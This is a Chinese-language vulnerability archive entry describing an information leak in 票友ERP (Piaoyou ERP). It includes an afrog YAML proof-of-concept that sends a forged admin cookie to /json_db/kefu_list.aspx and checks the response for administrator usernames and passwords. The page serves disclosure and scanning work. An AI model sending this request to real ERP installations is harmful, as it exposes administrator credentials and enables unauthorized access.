---
title: 'piaoyou-erp-kefu-list-fileread: 票友ERP系统kefu_list存在信息泄露'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 票友ERP系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/piaoyou-erp-kefu-list-fileread.yaml
biupoc_url: https://poc.biu.life/ti/A6t6LWKzk_HER0ObfzjYe9g2LJNEagw_BsBOLFKm_oRDx_rPHfGmRDlUZt-kZM6-CUCwYEHaMsP3dkfOD-PYblrdFSRaFHtx13IDnz8MAJyGeDi-hpQegWLdlQNqqkXjPw
references:
- https://github.com/LJY00008888/-POC/tree/main/%E7%A5%A8%E5%8F%8BERP%E7%B3%BB%E7%BB%9Fkefu_list%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-16326
---

# piaoyou-erp-kefu-list-fileread: 票友ERP系统kefu_list存在信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/A6t6LWKzk_HER0ObfzjYe9g2LJNEagw_BsBOLFKm_oRDx_rPHfGmRDlUZt-kZM6-CUCwYEHaMsP3dkfOD-PYblrdFSRaFHtx13IDnz8MAJyGeDi-hpQegWLdlQNqqkXjPw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：票友ERP系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

票友ERP系统存在信息泄露漏洞，未经授权的攻击者可通过该漏洞获取管理员账号密码信息。

## PoC

```yaml
id: piaoyou-erp-kefu-list-fileread

info:
  name: 票友ERP系统kefu_list存在信息泄露
  author: avic123
  severity: high
  verified: true
  description: |-
    票友ERP系统存在信息泄露漏洞，未经授权的攻击者可通过该漏洞获取管理员账号密码信息。
  reference:
    - https://www.ddpoc.com/DVB-2025-9810.html
  tags: piaoyou,erp,fileread
  created: 2025/08/25

set:
  hostname: request.url.host

rules:
  r0:
    request:
      method: GET
      path: /json_db/kefu_list.aspx?stype=0&_search=false&nd=1751246532981&rows=25&page=1&sidx=id&sord=asc
      headers:
        Cookie: pyerpcookie=loginname=admin
    expression: response.status == 200 && response.body.bcontains(b'username') && response.body.bcontains(b'password') && response.body.bcontains(b'系统管理员')
expression: r0()
```

独立文件：[`pocs/2025/2025_piaoyou-erp-kefu-list-fileread-票友erp系统kefu-list存在信息泄露.yaml`](../../pocs/2025/2025_piaoyou-erp-kefu-list-fileread-票友erp系统kefu-list存在信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/piaoyou-erp-kefu-list-fileread.yaml
- https://github.com/LJY00008888/-POC/tree/main/%E7%A5%A8%E5%8F%8BERP%E7%B3%BB%E7%BB%9Fkefu_list%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-16326
